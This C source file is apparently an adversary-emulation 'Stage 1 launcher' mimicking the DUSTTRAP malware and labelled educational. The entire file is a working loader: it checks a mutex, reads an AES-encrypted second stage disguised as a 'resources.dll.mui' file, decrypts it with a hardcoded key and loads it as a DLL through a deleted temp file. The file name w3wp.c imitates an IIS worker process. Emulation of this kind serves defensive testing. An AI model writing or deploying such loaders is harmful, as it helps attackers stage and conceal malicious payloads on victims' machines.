// w3wp.c - Stage 1 Launcher for DUSTTRAP Emulation
// Educational use only
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wincrypt.h>

#define MUTEX_NAME "ICMzUEkdLNayBdWF"
#define AES_KEY "JACOBTHREATSPACE"
#define AES_KEYLEN 16
#define AES_IVLEN 16
#define MUI_FILENAME "resources.dll.mui"

// Helper: Read file into memory
unsigned char* read_file(const char* filename, DWORD* out_size) {
    FILE* f = fopen(filename, "rb");
    if (!f) return NULL;
    fseek(f, 0, SEEK_END);
    long sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    unsigned char* buf = (unsigned char*)malloc(sz);
    if (!buf) { fclose(f); return NULL; }
    fread(buf, 1, sz, f);
    fclose(f);
    *out_size = sz;
    return buf;
}

// Helper: AES-128-CFB decryption using CryptoAPI
int aes_decrypt(const unsigned char* in, DWORD in_len, unsigned char* out, DWORD* out_len, const unsigned char* key, const unsigned char* iv) {
    HCRYPTPROV hProv = 0;
    HCRYPTKEY hKey = 0;
    HCRYPTHASH hHash = 0;
    int ret = 0;
    BYTE keybuf[AES_KEYLEN];
    memcpy(keybuf, key, AES_KEYLEN);
    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) goto cleanup;
    if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) goto cleanup;
    if (!CryptHashData(hHash, keybuf, AES_KEYLEN, 0)) goto cleanup;
    if (!CryptDeriveKey(hProv, CALG_AES_128, hHash, 0, &hKey)) goto cleanup;
    DWORD mode = CRYPT_MODE_CFB;
    if (!CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&mode, 0)) goto cleanup;
    if (!CryptSetKeyParam(hKey, KP_IV, (BYTE*)iv, 0)) goto cleanup;
    memcpy(out, in, in_len);
    *out_len = in_len;
    if (!CryptDecrypt(hKey, 0, TRUE, 0, out, out_len)) goto cleanup;
    ret = 1;
cleanup:
    if (hHash) CryptDestroyHash(hHash);
    if (hKey) CryptDestroyKey(hKey);
    if (hProv) CryptReleaseContext(hProv, 0);
    return ret;
}

// Helper: Reflective DLL loader (stub, to be implemented or replaced with library)
int reflective_load(const unsigned char* pe_buf, DWORD pe_size) {
    // For demo: Write to temp file and LoadLibrary (not stealthy, but educational)
    char tmp_path[MAX_PATH];
    GetTempFileNameA(".", "dll", 0, tmp_path);
    FILE* f = fopen(tmp_path, "wb");
    if (!f) return 0;
    fwrite(pe_buf, 1, pe_size, f);
    fclose(f);
    HMODULE h = LoadLibraryA(tmp_path);
    DeleteFileA(tmp_path);
    return h != NULL;
}

int main() {
    // Mutex check
    HANDLE hMutex = CreateMutexA(NULL, FALSE, MUTEX_NAME);
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        printf("[!] Instance already running. Exiting.\n");
        return 1;
    }
    // Read encrypted MUI file
    DWORD enc_size = 0;
    unsigned char* enc_buf = read_file(MUI_FILENAME, &enc_size);
    if (!enc_buf) {
        printf("[!] Failed to read %s\n", MUI_FILENAME);
        return 1;
    }
    // Prepare key and IV
    unsigned char key[AES_KEYLEN] = {0};
    memcpy(key, AES_KEY, AES_KEYLEN);
    unsigned char iv[AES_IVLEN] = {0};
    // For demo, IV is all zero. In real use, store IV with ciphertext.
    // Decrypt
    unsigned char* dec_buf = (unsigned char*)malloc(enc_size);
    DWORD dec_size = 0;
    if (!aes_decrypt(enc_buf, enc_size, dec_buf, &dec_size, key, iv)) {
        printf("[!] AES decryption failed\n");
        free(enc_buf);
        free(dec_buf);
        return 1;
    }
    free(enc_buf);
    // Reflectively load decrypted PE (Stage 2)
    if (!reflective_load(dec_buf, dec_size)) {
        printf("[!] Failed to load Stage 2\n");
        free(dec_buf);
        return 1;
    }
    free(dec_buf);
    return 0;
}
